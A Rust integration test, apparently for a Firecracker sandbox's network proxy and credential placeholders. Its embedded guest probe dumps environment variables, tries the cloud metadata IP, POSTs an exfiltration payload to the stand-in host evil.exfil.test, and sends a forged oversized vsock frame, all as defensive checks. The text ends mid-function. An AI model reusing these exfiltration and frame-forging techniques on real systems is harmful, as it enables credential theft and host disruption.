#![cfg(target_os = "linux")]

use std::collections::BTreeMap;
use std::fs::{self, File};
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use ampul_core::proto::StreamKind;
use ampul_core::types::Arch;
use ampul_hypervisor::firecracker::FirecrackerVmSession;
use ampul_hypervisor::{ExecRequest, SandboxStartConfig};
use ampul_image::ext4::{Ext4Builder, Ext4Meta};
use ampul_image::runtime_assets::{ensure_initramfs, ensure_kernel};
use ampul_netproxy::{AuditAction, GUEST_PROXY_CA_PATH, PreparedNetworkPolicy};

const REAL_SECRET: &str = "sk-live-ampul-kvm-zero-exposure-7a6b5c4d3e2f1098-sentinel";

/// Distroless static Linux x86_64 musl adversarial probe (runs as unprivileged uid=1000).
const SLICE2_PROBE_SRC: &str = r#"
use std::env;
use std::fs::{self, File};
use std::io::{Read, Write, stdout};
use std::net::{Ipv4Addr, Shutdown, SocketAddrV4, TcpStream};
use std::thread;
use std::time::Duration;

const AF_VSOCK: i32 = 40;
const SOCK_STREAM: i32 = 1;
const VMADDR_CID_ANY: u32 = u32::MAX;

#[repr(C)]
struct SockAddrVm {
    svm_family: u16,
    svm_reserved1: u16,
    svm_port: u32,
    svm_cid: u32,
    svm_flags: u8,
    svm_zero: [u8; 3],
}

unsafe extern "C" {
    fn socket(domain: i32, ty: i32, protocol: i32) -> i32;
    fn bind(fd: i32, addr: *const u8, addrlen: u32) -> i32;
    fn listen(fd: i32, backlog: i32) -> i32;
    fn accept(fd: i32, addr: *mut u8, addrlen: *mut u32) -> i32;
    fn write(fd: i32, buf: *const core::ffi::c_void, count: usize) -> isize;
    fn close(fd: i32) -> i32;
}

fn main() {
    let args: Vec<String> = env::args().collect();
    let mode = args.get(1).map(String::as_str).unwrap_or("help");
    match mode {
        "env_and_ca" => {
            let mut dump = String::new();
            let mut vars: Vec<(String, String)> = env::vars().collect();
            vars.sort();
            for (k, v) in &vars {
                dump.push_str(&format!("{k}={v}\n"));
            }
            let _ = fs::write("/work/guest_env_dump.txt", &dump);
            let ca_path = env::var("SSL_CERT_FILE").unwrap_or_default();
            let ca_pem = fs::read_to_string(&ca_path).unwrap_or_default();
            let has_ca = ca_pem.contains("-----BEGIN CERTIFICATE-----");
            print!("{dump}CA_PRESENT={has_ca} CA_LEN={}\n", ca_pem.len());
        }
        "direct_tcp" => {
            let ip: Ipv4Addr = args[2].parse().expect("ip");
            let port: u16 = args[3].parse().expect("port");
            let timeout_ms: u64 = args[4].parse().expect("timeout_ms");
            let addr = SocketAddrV4::new(ip, port);
            match TcpStream::connect_timeout(&addr.into(), Duration::from_millis(timeout_ms)) {
                Ok(_) => {
                    println!("CONNECTED {ip}:{port}");
                    std::process::exit(0);
                }
                Err(e) => {
                    println!("BLOCKED {ip}:{port} err={e}");
                    std::process::exit(10);
                }
            }
        }
        "proxy_http" => {
            let proxy_ip: Ipv4Addr = args[2].parse().expect("proxy_ip");
            let proxy_port: u16 = args[3].parse().expect("proxy_port");
            let method = &args[4];
            let url = &args[5];
            let host_hdr = &args[6];
            let body = &args[7];
            let save_path = &args[8];
            let token = env::var("OPENAI_API_KEY").unwrap_or_default();

            let addr = SocketAddrV4::new(proxy_ip, proxy_port);
            let mut stream = TcpStream::connect_timeout(&addr.into(), Duration::from_secs(5))
                .expect("connect proxy");
            let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
            let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));

            let req = format!(
                "{method} {url} HTTP/1.1\r\nHost: {host_hdr}\r\nAuthorization: Bearer {token}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            stream.write_all(req.as_bytes()).expect("write request");
            let _ = stream.flush();
            let _ = stream.shutdown(Shutdown::Write);

            let mut resp = Vec::new();
            let _ = stream.read_to_end(&mut resp);
            if save_path != "-" {
                let mut f = File::create(save_path).expect("create save file");
                f.write_all(&resp).expect("write save file");
                let _ = f.sync_all();
            }
            stdout().write_all(&resp).expect("write stdout");
        }
        "proxy_connect" => {
            let proxy_ip: Ipv4Addr = args[2].parse().expect("proxy_ip");
            let proxy_port: u16 = args[3].parse().expect("proxy_port");
            let authority = &args[4];
            let addr = SocketAddrV4::new(proxy_ip, proxy_port);
            let mut stream = TcpStream::connect_timeout(&addr.into(), Duration::from_secs(5))
                .expect("connect proxy");
            let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
            let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
            let req = format!(
                "CONNECT {authority} HTTP/1.1\r\nHost: {authority}\r\nProxy-Connection: close\r\n\r\n"
            );
            stream.write_all(req.as_bytes()).expect("write connect");
            let _ = stream.flush();

            let mut head = Vec::new();
            let mut byte = [0u8; 1];
            while head.len() < 4096 {
                match stream.read(&mut byte) {
                    Ok(0) | Err(_) => break,
                    Ok(_) => {
                        head.push(byte[0]);
                        if head.ends_with(b"\r\n\r\n") {
                            break;
                        }
                    }
                }
            }
            stdout().write_all(&head).expect("write connect head");
        }
        "malicious_vsock" => {
            let port: u32 = args[2].parse().expect("vsock port");
            let claimed_len: u32 = args[3].parse().expect("claimed len");
            unsafe {
                let lfd = socket(AF_VSOCK, SOCK_STREAM, 0);
                if lfd < 0 {
                    eprintln!("socket(AF_VSOCK) failed");
                    std::process::exit(20);
                }
                let sa = SockAddrVm {
                    svm_family: AF_VSOCK as u16,
                    svm_reserved1: 0,
                    svm_port: port,
                    svm_cid: VMADDR_CID_ANY,
                    svm_flags: 0,
                    svm_zero: [0; 3],
                };
                if bind(
                    lfd,
                    (&sa as *const SockAddrVm).cast::<u8>(),
                    std::mem::size_of::<SockAddrVm>() as u32,
                ) != 0
                {
                    close(lfd);
                    eprintln!("bind(AF_VSOCK, {port}) failed");
                    std::process::exit(21);
                }
                if listen(lfd, 4) != 0 {
                    close(lfd);
                    eprintln!("listen(AF_VSOCK) failed");
                    std::process::exit(22);
                }
                println!("MALICIOUS_VSOCK_LISTENING:{port}");
                let _ = stdout().flush();

                let cfd = accept(lfd, std::ptr::null_mut(), std::ptr::null_mut());
                if cfd < 0 {
                    close(lfd);
                    eprintln!("accept(AF_VSOCK) failed");
                    std::process::exit(23);
                }
                let mut forged = Vec::with_capacity(12);
                forged.extend_from_slice(&claimed_len.to_le_bytes());
                forged.extend_from_slice(&16u32.to_le_bytes());
                forged.extend_from_slice(b"JUNK");
                let _ = write(cfd, forged.as_ptr().cast(), forged.len());
                thread::sleep(Duration::from_millis(80));
                close(cfd);
                close(lfd);
                println!("MALICIOUS_VSOCK_SENT:{claimed_len}");
            }
        }
        other => {
            eprintln!("unknown mode: {other}");
            std::process::exit(2);
        }
    }
}
"#;

#[derive(Clone, Debug)]
struct RecordedUpstreamReq {
    method: String,
    path: String,
    auth_header: Option<String>,
    body: String,
}

struct MockLoopbackUpstream {
    port: u16,
    hits: Arc<AtomicUsize>,
    requests: Arc<Mutex<Vec<RecordedUpstreamReq>>>,
    stop: Arc<AtomicBool>,
    handle: Option<std::thread::JoinHandle<()>>,
}

impl MockLoopbackUpstream {
    fn start(expected_secret: Option<String>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind loopback mock");
        let port = listener.local_addr().expect("addr").port();
        listener.set_nonblocking(true).expect("nonblocking");

        let hits = Arc::new(AtomicUsize::new(0));
        let requests = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(AtomicBool::new(false));
        let hits_t = Arc::clone(&hits);
        let reqs_t = Arc::clone(&requests);
        let stop_t = Arc::clone(&stop);

        let handle = std::thread::spawn(move || {
            while !stop_t.load(Ordering::Relaxed) {
                match listener.accept() {
                    Ok((stream, _)) => {
                        hits_t.fetch_add(1, Ordering::SeqCst);
                        handle_mock_http_conn(stream, &reqs_t, expected_secret.as_deref());
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        std::thread::sleep(Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        Self {
            port,
            hits,
            requests,
            stop,
            handle: Some(handle),
        }
    }

    fn hits(&self) -> usize {
        self.hits.load(Ordering::SeqCst)
    }

    fn requests(&self) -> Vec<RecordedUpstreamReq> {
        self.requests.lock().unwrap().clone()
    }
}

impl Drop for MockLoopbackUpstream {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(h) = self.handle.take() {
            let _ = h.join();
        }
    }
}

fn handle_mock_http_conn(
    mut stream: TcpStream,
    reqs: &Arc<Mutex<Vec<RecordedUpstreamReq>>>,
    expected_secret: Option<&str>,
) {
    let _ = stream.set_nonblocking(false);
    let _ = stream.set_read_timeout(Some(Duration::from_secs(3)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(3)));

    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    let mut header_end = None;
    let mut content_len = 0usize;

    while buf.len() < 256 * 1024 {
        match stream.read(&mut tmp) {
            Ok(0) => break,
            Ok(n) => {
                buf.extend_from_slice(&tmp[..n]);
                if header_end.is_none() {
                    if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        let hend = pos + 4;
                        header_end = Some(hend);
                        let head_s = String::from_utf8_lossy(&buf[..pos]);
                        for line in head_s.lines().skip(1) {
                            if let Some((k, v)) = line.split_once(':') {
                                if k.trim().eq_ignore_ascii_case("content-length") {
                                    content_len = v.trim().parse().unwrap_or(0);
                                }
                            }
                        }
                    }
                }
                if let Some(hend) = header_end {
                    if buf.len() >= hend + content_len {
                        break;
                    }
                }
            }
            Err(_) => break,
        }
    }

    let Some(hend) = header_end else {
        return;
    };
    let head_s = String::from_utf8_lossy(&buf[..hend - 4]).into_owned();
    let mut lines = head_s.lines();
    let req_line = lines.next().unwrap_or("");
    let mut parts = req_line.split_whitespace();
    let method = parts.next().unwrap_or("").to_string();
    let path = parts.next().unwrap_or("").to_string();
    let mut auth_header = None;
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            if k.trim().eq_ignore_ascii_case("authorization") {
                auth_header = Some(v.trim().to_string());
            }
        }
    }
    let body_end = (hend + content_len).min(buf.len());
    let body = String::from_utf8_lossy(&buf[hend..body_end]).into_owned();

    reqs.lock().unwrap().push(RecordedUpstreamReq {
        method: method.clone(),
        path: path.clone(),
        auth_header: auth_header.clone(),
        body,
    });

    let (status_line, resp_body) = match expected_secret {
        Some(secret) => {
            let expected_auth = format!("Bearer {secret}");
            if auth_header.as_deref() == Some(expected_auth.as_str()) {
                if path == "/v1/echo-secret" {
                    (
                        "HTTP/1.1 200 OK",
                        format!(r#"{{"ok":true,"echo":"{secret}","endpoint":"echo-secret"}}"#),
                    )
                } else {
                    (
                        "HTTP/1.1 200 OK",
                        format!(
                            r#"{{"ok":true,"authorized":true,"method":"{method}","path":"{path}"}}"#
                        ),
                    )
                }
            } else {
                (
                    "HTTP/1.1 401 Unauthorized",
                    r#"{"ok":false,"error":"invalid_authorization"}"#.to_string(),
                )
            }
        }
        None => ("HTTP/1.1 200 OK", r#"{"ok":true,"evil":true}"#.to_string()),
    };

    let resp = format!(
        "{status_line}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{resp_body}",
        resp_body.len()
    );
    let _ = stream.write_all(resp.as_bytes());
    let _ = stream.flush();
}

fn compile_slice2_probe_x86_64(dir: &Path) -> PathBuf {
    let src = dir.join("slice2_probe.rs");
    let out = dir.join("slice2-probe");
    fs::write(&src, SLICE2_PROBE_SRC).expect("write slice2 probe src");

    let sysroot_out = Command::new("rustc")
        .args(["--print", "sysroot"])
        .output()
        .expect("rustc sysroot");
    let sysroot = PathBuf::from(String::from_utf8_lossy(&sysroot_out.stdout).trim());
    let lld = fs::read_dir(sysroot.join("lib/rustlib"))
        .expect("read rustlib")
        .flatten()
        .map(|e| e.path().join("bin/rust-lld"))
        .find(|p| p.is_file())
        .expect("rust-lld not found");

    let status = Command::new("rustc")
        .args([
            "--edition=2024",
            "-O",
            "--target",
            "x86_64-unknown-linux-musl",
            "-C",
            "linker-flavor=ld.lld",
            "-C",
            "target-feature=+crt-static",
            "-C",
            "strip=symbols",
        ])
        .arg(format!("-Clinker={}", lld.display()))
        .arg(&src)
        .arg("-o")
        .arg(&out)
        .status()
        .expect("compile x86_64 slice2 probe");
    assert!(status.success(), "rustc failed compiling x86_64 slice2 probe");
    out
}

fn build_slice2_ext4(path: &Path, probe_bytes: &[u8], disk_mib: u32) {
    let mut builder = Ext4Builder::create(path, disk_mib).expect("create ext4");
    builder
        .add_dir(
            "/bin",
            Ext4Meta {
                mode: 0o755,
                ..Ext4Meta::default()
            },
        )
        .expect("add /bin");
    builder
        .add_file_bytes(
            "/bin/slice2-probe",
            probe_bytes,
            Ext4Meta {
                mode: 0o755,
                ..Ext4Meta::default()
            },
        )
        .expect("add slice2-probe");
    builder
        .add_dir(
            "/work",
            Ext4Meta {
                mode: 0o777,
                uid: 1000,
                gid: 1000,
                ..Ext4Meta::default()
            },
        )
        .expect("add /work");
    builder
        .add_dir(
            "/etc",
            Ext4Meta {
                mode: 0o755,
                ..Ext4Meta::default()
            },
        )
        .expect("add /etc");
    builder.finish().expect("finish ext4");
}

fn count_needle_in_bytes(haystack: &[u8], needle: &[u8]) -> usize {
    if needle.is_empty() || haystack.len() < needle.len() {
        return 0;
    }
    haystack.windows(needle.len()).filter(|w| *w == needle).count()
}

fn count_needle_in_file(path: &Path, needle: &[u8]) -> (u64, usize) {
    assert!(!needle.is_empty());
    let mut f = File::open(path).expect("open file for byte scan");
    let overlap = needle.len() - 1;
    let chunk_size = 4 * 1024 * 1024;
    let mut buf = vec![0u8; chunk_size];
    let mut carry = Vec::with_capacity(overlap);
    let mut total_bytes = 0u64;
    let mut matches = 0usize;

    loop {
        let n = f.read(&mut buf).expect("read chunk");
        if n == 0 {
            break;
        }
        total_bytes += n as u64;
        if carry.is_empty() {
            matches += count_needle_in_bytes(&buf[..n], needle);
        } else {
            let mut combined = Vec::with_capacity(carry.len() + n);
            combined.extend_from_slice(&carry);
            combined.extend_from_slice(&buf[..n]);
            matches += count_needle_in_bytes(&combined, needle);
        }
        carry.clear();
        if n >= overlap {
            carry.extend_from_slice(&buf[n - overlap..n]);
        } else {
            carry.extend_from_slice(&buf[..n]);
        }
    }
    (total_bytes, matches)
}

fn host_max_rss_bytes() -> u64 {
    let mut ru: libc::rusage = unsafe { std::mem::zeroed() };
    let rc = unsafe { libc::getrusage(libc::RUSAGE_SELF, &mut ru) };
    if rc == 0 {
        // On Linux, ru_maxrss is reported in KiB.
        (ru.ru_maxrss as u64).saturating_mul(1024)
    } else {
        0
    }
}

/// Offline adversarial Slice 2 real-hardware verification on Linux x86_64 Firecracker KVM.
/// Covers all 5 gates PLUS raw uncompressed 256 MiB guest physical RAM scan!
#[test]
fn slice2_zero_exposure_north_boundary_real_kvm() {
    assert_eq!(
        count_needle_in_bytes(
            format!("prefix-{REAL_SECRET}-suffix").as_bytes(),
            REAL_SECRET.as_bytes()
        ),
        1
    );

    let work = tempfile::tempdir().expect("tempdir");
    let probe_elf = compile_slice2_probe_x86_64(work.path());
    let probe_bytes = fs::read(&probe_elf).expect("read slice2 probe elf");
    let disk_path = work.path().join("slice2-guest.ext4");
    build_slice2_ext4(&disk_path, &probe_bytes, 64);

    let kernel = ensure_kernel(Arch::X86_64).expect("x86_64 kernel");
    let initramfs = ensure_initramfs(Arch::X86_64, None).expect("x86_64 initramfs");

    let allowed_upstream = MockLoopbackUpstream::start(Some(REAL_SECRET.to_string()));
    let evil_upstream = MockLoopbackUpstream::start(None);

    let yaml_path = work.path().join("ampul.yaml");
    let yaml = r#"
version: "2"
name: slice2-kvm-zero-exposure-gate
image: distroless:local
workdir: /work
resources:
  vcpus: 2
  ram_mib: 256
  disk_mib: 64
network:
  mode: proxy
  block_private_ips: true
  allow:
    - host: api.allowed.test
      paths: ["/v1/*"]
      methods: ["POST"]
credentials:
  - env: OPENAI_API_KEY
    from_host_env: HOST_REAL_OPENAI_KEY
    hosts: ["api.allowed.test"]
    paths: ["/v1/*"]
    methods: ["POST"]
"#;
    fs::write(&yaml_path, yaml).expect("write ampul.yaml");

    let mut host_secret_store = BTreeMap::new();
    host_secret_store.insert("HOST_REAL_OPENAI_KEY", REAL_SECRET.to_string());

    let mut policy = PreparedNetworkPolicy::from_yaml_file(&yaml_path, |name| {
        host_secret_store.get(name).cloned()
    })
    .expect("mount ampul.yaml");

    policy.proxy_config.local_upstream_overrides.insert(
        "api.allowed.test".to_string(),
        ("127.0.0.1".to_string(), allowed_upstream.port),
    );
    policy.proxy_config.local_upstream_overrides.insert(
        "evil.exfil.test".to_string(),
        ("127.0.0.1".to_string(), evil_upstream.port),
    );

    let placeholder = policy.placeholders["OPENAI_API_KEY"].clone();
    assert!(placeholder.starts_with("amp_tok_"));
    assert!(policy.guest_env.iter().all(|kv| !kv.contains(REAL_SECRET)));

    let cfg = SandboxStartConfig {
        kernel_path: kernel,
        initramfs_path: initramfs,
        disk_path: disk_path.clone(),
        vcpus: 2,
        ram_mib: 256,
        net_proxy: Some(policy.proxy_config.clone()),
    };
    let mut vm = FirecrackerVmSession::start(&cfg).expect("start Slice 2 Firecracker KVM VM");
    eprintln!(
        "[KVM Slice 2] VM booted in {} ms | allowed_mock=127.0.0.1:{} | evil_mock=127.0.0.1:{} | placeholder={placeholder}",
        vm.boot_ready_ms(),
        allowed_upstream.port,
        evil_upstream.port
    );

    let mut all_stdout = Vec::<u8>::new();
    let mut all_stderr = Vec::<u8>::new();

    // Check guest env & CA mount
    let env_res = vm
        .exec(
            &ExecRequest {
                uid: 1000,
                gid: 1000,
                workdir: "/work".into(),
                argv: vec!["/bin/slice2-probe".into(), "env_and_ca".into()],
                env: policy.guest_env.clone(),
                ..ExecRequest::default()
            },
            None,
        )
        .expect("guest env_and_ca");
    assert_eq!(env_res.exit_code, 0);
    let env_stdout = String::from_utf8_lossy(&env_res.stdout).into_owned();
    all_stdout.extend_from_slice(&env_res.stdout);
    all_stderr.extend_from_slice(&env_res.stderr);
    assert!(env_stdout.contains(&format!("OPENAI_API_KEY={placeholder}")));
    assert!(
        env_stdout.contains("CA_PRESENT=true"),
        "CA cert missing at {GUEST_PROXY_CA_PATH}: {env_stdout}"
    );
    assert!(!env_stdout.contains(REAL_SECRET));

    // Gate 1: L3 physical drop for 169.254.169.254:80 & 1.1.1.1:80
    for target_ip in ["169.254.169.254", "1.1.1.1"] {
        let res = vm
            .exec(
                &ExecRequest {
                    uid: 1000,
                    gid: 1000,
                    workdir: "/work".into(),
                    argv: vec![
                        "/bin/slice2-probe".into(),
                        "direct_tcp".into(),
                        target_ip.into(),
                        "80".into(),
                        "600".into(),
                    ],
                    env: policy.guest_env.clone(),
                    ..ExecRequest::default()
                },
                None,
            )
            .expect("direct_tcp");
        all_stdout.extend_from_slice(&res.stdout);
        all_stderr.extend_from_slice(&res.stderr);
        let out = String::from_utf8_lossy(&res.stdout);
        eprintln!(
            "[KVM Slice 2][Gate 1] direct_tcp {target_ip}:80 -> exit={} out={}",
            res.exit_code,
            out.trim()
        );
        assert_eq!(res.exit_code, 10);
        assert!(out.contains("BLOCKED"));
    }
    let audit_l3 = vm.audit_snapshot();
    assert!(audit_l3.blocked_l3_ips.contains("169.254.169.254"));
    assert!(audit_l3.blocked_l3_ips.contains("1.1.1.1"));

    // Gate 2: L7 denied domain / Method / Path / traversal / CONNECT
    for (label, method, url, host_hdr, body) in [
        (
            "evil_exfil_domain",
            "POST",
            "http://evil.exfil.test/steal",
            "evil.exfil.test",
            r#"{"exfil":"steal_key"}"#,
        ),
        (
            "wrong_method_delete",
            "DELETE",
            "http://api.allowed.test/v1/responses",
            "api.allowed.test",
            "{}",
        ),
        (
            "wrong_path_v2",
            "POST",
            "http://api.allowed.test/v2/admin",
            "api.allowed.test",
            "{}",
        ),
        (
            "path_traversal",
            "POST",
            "http://api.allowed.test/v1/../v2/admin",
            "api.allowed.test",
            "{}",
        ),
    ] {
        let res = vm
            .exec(
                &ExecRequest {
                    uid: 1000,
                    gid: 1000,
                    workdir: "/work".into(),
                    argv: vec![
                        "/bin/slice2-probe".into(),
                        "proxy_http".into(),
                        "10.0.2.2".into(),
                        "8080".into(),
                        method.into(),
                        url.into(),
                        host_hdr.into(),
                        body.into(),
                        format!("/work/resp_{label}.txt"),
                    ],
                    env: policy.guest_env.clone(),
                    ..ExecRequest::default()
                },
                None,
            )
            .expect("proxy_http denied");
        all_stdout.extend_from_slice(&res.stdout);
        all_stderr.extend_from_slice(&res.stderr);
        let out = String::from_utf8_lossy(&res.stdout);
        let first_line = out.lines().next().unwrap_or("");
        eprintln!("[KVM Slice 2][Gate 2] {label}: {first_line}");
        assert!(first_line.starts_with("HTTP/1.1 403"), "got: {out}");
    }

    let conn_evil = vm
        .exec(
            &ExecRequest {
                uid: 1000,
                gid: 1000,
                workdir: "/work".into(),
                argv: vec![
                    "/bin/slice2-probe".into(),
                    "proxy_connect".into(),
                    "10.0.2.2".into(),
                    "8080".into(),
                    "evil.exfil.test:443".into(),
                ],
                env: policy.guest_env.clone(),
                ..ExecRequest::default()
            },
            None,
        )
        .expect("connect evil");
    all_stdout.extend_from_slice(&conn_evil.stdout);
    all_stderr.extend_from_slice(&conn_evil.stderr);
    assert!(String::from_utf8_lossy(&conn_evil.stdout).starts_with("HTTP/1.1 403"));
    assert_eq!(evil_upstream.hits(), 0);
    assert_eq!(allowed_upstream.hits(), 0);

    // Gate 3: Whitelisted POST + echo scrubbing + CONNECT allowed
    let ok_res = vm
        .exec(
            &ExecRequest {
                uid: 1000,
                gid: 1000,
                workdir: "/work".into(),
                argv: vec![
                    "/bin/slice2-probe".into(),
                    "proxy_http".into(),
                    "10.0.2.2".into(),
                    "8080".into(),
                    "POST".into(),
                    "http://api.allowed.test/v1/responses".into(),
                    "api.allowed.test".into(),
                    r#"{"prompt":"slice2-real-kvm"}"#.into(),
                    "/work/resp_allowed.txt".into(),
                ],
                env: policy.guest_env.clone(),
                ..ExecRequest::default()
            },
            None,
        )
        .expect("proxy_http allowed");
    all_stdout.extend_from_slice(&ok_res.stdout);
    all_stderr.extend_from_slice(&ok_res.stderr);
    let ok_out = String::from_utf8_lossy(&ok_res.stdout);
    eprintln!(
        "[KVM Slice 2][Gate 3a] POST api.allowed.test/v1/responses -> {}",
        ok_out.lines().next().unwrap_or("")
    );
    assert!(ok_out.starts_with("HTTP/1.1 200 OK"), "got: {ok_out}");
    assert!(ok_out.contains(r#""authorized":true"#));
    let reqs = allowed_upstream.requests();
    assert_eq!(reqs.len(), 1);
    assert_eq!(reqs[0].method, "POST");
    assert_eq!(reqs[0].path, "/v1/responses");
    assert_eq!(reqs[0].body, r#"{"prompt":"slice2-real-kvm"}"#);
    assert_eq!(
        reqs[0].auth_header.as_deref(),
        Some(format!("Bearer {REAL_SECRET}").as_str())
    );

    let echo_res = vm
        .exec(
            &ExecRequest {
                uid: 1000,
                gid: 1000,
                workdir: "/work".into(),
                argv: vec![
                    "/bin/slice2-probe".into(),
                    "proxy_http".into(),
                    "10.0.2.2".into(),
                    "8080".into(),
                    "POST".into(),
                    "http://api.allowed.test/v1/echo-secret".into(),
                    "api.allowed.test".into(),
                    r#"{"check":"echo"}"#.into(),
                    "/work/resp_echo.txt".into(),
                ],
                env: policy.guest_env.clone(),
                ..ExecRequest::default()
            },
            None,
        )
        .expect("echo-secret");
    all_stdout.extend_from_slice(&echo_res.stdout);
    all_stderr.extend_from_slice(&echo_res.stderr);
    let echo_out = String::from_utf8_lossy(&echo_res.stdout);
    eprintln!(
        "[KVM Slice 2][Gate 3b] POST api.allowed.test/v1/echo-secret -> {} (scrubbed={})",
        echo_out.lines().next().unwrap_or(""),
        echo_out.contains("[REDACTED:OPENAI_API_KEY]")
    );
    assert!(echo_out.starts_with("HTTP/1.1 200 OK"));
    assert!(echo_out.contains("[REDACTED:OPENAI_API_KEY]"));
    assert!(!echo_out.contains(REAL_SECRET));

    let conn_ok = vm
        .exec(
            &ExecRequest {
                uid: 1000,
                gid: 1000,
                workdir: "/work".into(),
                argv: vec![
                    "/bin/slice2-probe".into(),
                    "proxy_connect".into(),
                    "10.0.2.2".into(),
                    "8080".into(),
                    "api.allowed.test:443".into(),
                ],
                env: policy.guest_env.clone(),
                ..ExecRequest::default()
            },
            None,
        )
        .expect("connect ok");
    all_stdout.extend_from_slice(&conn_ok.stdout);
    all_stderr.extend_from_slice(&conn_ok.stderr);
    assert!(String::from_utf8_lossy(&conn_ok.stdout).starts_with("HTTP/1.1 200"));

    // Gate 4: Oversized malicious 256 MiB vsock frame over REAL Firecracker hybrid vsock
    let forged_len: u32 = 256 * 1024 * 1024;
    let vsock_ready = Arc::new(AtomicBool::new(false));
    let vsock_ready_cb = Arc::clone(&vsock_ready);
    let cb = Arc::new(move |stream: StreamKind, data: &[u8]| {
        if stream == StreamKind::Stdout
            && String::from_utf8_lossy(data).contains("MALICIOUS_VSOCK_LISTENING:5299")
        {
            vsock_ready_cb.store(true, Ordering::SeqCst);
        }
    });
    let (_exec_id, mal_rx) = vm
        .mux()
        .expect("mux")
        .start_exec(
            &ExecRequest {
                uid: 1000,
                gid: 1000,
                workdir: "/work".into(),
                argv: vec![
                    "/bin/slice2-probe".into(),
                    "malicious_vsock".into(),
                    "5299".into(),
                    forged_len.to_string(),
                ],
                timeout_ms: Some(5_000),
                ..ExecRequest::default()
            },
            Some(cb),
        )
        .expect("start malicious_vsock");

    let wait_t0 = Instant::now();
    while !vsock_ready.load(Ordering::SeqCst) {
        assert!(wait_t0.elapsed() < Duration::from_secs(3));
        std::thread::sleep(Duration::from_millis(5));
    }

    let rss_before = host_max_rss_bytes();
    let mal_chan = vm
        .connect_vsock_channel(5299)
        .expect("connect to malicious guest vsock 5299");
    let mal_err = mal_chan
        .mux()
        .ping()
        .expect_err("malicious 256 MiB frame MUST be rejected");
    let last_err = mal_chan.mux().last_error().unwrap_or_default();
    let rss_after = host_max_rss_bytes();
    let rss_delta = rss_after.saturating_sub(rss_before);
    eprintln!(
        "[KVM Slice 2][Gate 4] Malicious 256 MiB vsock rejected: err=\"{mal_err}\" | last_error=\"{last_err}\" | rss_before={rss_before} rss_after={rss_after} delta={rss_delta} bytes"
    );
    assert!(last_err.contains("out of bounds") && last_err.contains(&forged_len.to_string()));
    assert!(rss_delta < 16 * 1024 * 1024);
    drop(mal_chan);

    let mal_exec = mal_rx
        .recv_timeout(Duration::from_secs(5))
        .expect("mal_rx")
        .expect("mal outcome");
    all_stdout.extend_from_slice(&mal_exec.stdout);
    all_stderr.extend_from_slice(&mal_exec.stderr);
    assert_eq!(mal_exec.exit_code, 0);
    assert_eq!(vm.mux().unwrap().ping().unwrap()["disk_mounted"], true);

    // Gate 5: Save UNCOMPRESSED 256 MiB Firecracker guest physical RAM snapshot + FULL BYTE SCANS!
    let ram_path = work.path().join("slice2-guest-ram.mem");
    let snap_disk = work.path().join("slice2-snap.ext4");
    let (snap, save_ms) = vm
        .save_live_snapshot(&ram_path, &snap_disk)
        .expect("save Firecracker uncompressed RAM dump");
    eprintln!(
        "[KVM Slice 2][Gate 5] Saved UNCOMPRESSED Firecracker RAM dump: {} bytes in {} ms",
        snap.mem_bytes, save_ms
    );
    assert_eq!(snap.mem_bytes, 256 * 1024 * 1024);

    let final_audit = vm.audit_snapshot();
    vm.shutdown();

    let env_hits = count_needle_in_bytes(env_stdout.as_bytes(), REAL_SECRET.as_bytes());
    let env_ph_hits = count_needle_in_bytes(env_stdout.as_bytes(), placeholder.as_bytes());
    let stdout_hits = count_needle_in_bytes(&all_stdout, REAL_SECRET.as_bytes());
    let stderr_hits = count_needle_in_bytes(&all_stderr, REAL_SECRET.as_bytes());
    let (ext4_bytes, ext4_hits) = count_needle_in_file(&disk_path, REAL_SECRET.as_bytes());
    let (_, ext4_ph_hits) = count_needle_in_file(&disk_path, placeholder.as_bytes());
    let (ram_bytes, ram_hits) = count_needle_in_file(&ram_path, REAL_SECRET.as_bytes());
    let (_, ram_ph_hits) = count_needle_in_file(&ram_path, placeholder.as_bytes());
    let audit_json = serde_json::to_string_pretty(&final_audit).expect("audit json");
    let audit_hits = count_needle_in_bytes(audit_json.as_bytes(), REAL_SECRET.as_bytes());

    eprintln!("[KVM Slice 2][Gate 5] Full byte-scan results (with placeholder positive control):");
    eprintln!(
        "  - guest_env ({} bytes): real_secret_hits={env_hits}, placeholder_hits={env_ph_hits}",
        env_stdout.len()
    );
    eprintln!(
        "  - guest_stdout ({} bytes): real_secret_hits={stdout_hits}",
        all_stdout.len()
    );
    eprintln!(
        "  - guest_stderr ({} bytes): real_secret_hits={stderr_hits}",
        all_stderr.len()
    );
    eprintln!(
        "  - guest_ext4 ({ext4_bytes} bytes): real_secret_hits={ext4_hits}, placeholder_hits={ext4_ph_hits}"
    );
    eprintln!(
        "  - guest_uncompressed_ram ({ram_bytes} bytes): real_secret_hits={ram_hits}, placeholder_hits={ram_ph_hits}"
    );
    eprintln!(
        "  - host_audit_json ({} bytes): real_secret_hits={audit_hits}",
        audit_json.len()
    );
    eprintln!("[KVM Slice 2] Final raw NetworkAuditSummary:\n{audit_json}");

    assert!(env_ph_hits >= 1);
    assert!(ext4_ph_hits >= 1);
    assert!(
        ram_ph_hits >= 1,
        "positive control: expected placeholder in raw uncompressed 256 MiB Firecracker guest RAM!"
    );
    assert_eq!(env_hits, 0);
    assert_eq!(stdout_hits, 0);
    assert_eq!(stderr_hits, 0);
    assert_eq!(ext4_hits, 0);
    assert_eq!(ram_hits, 0, "REAL_SECRET FOUND IN RAW GUEST PHYSICAL RAM!");
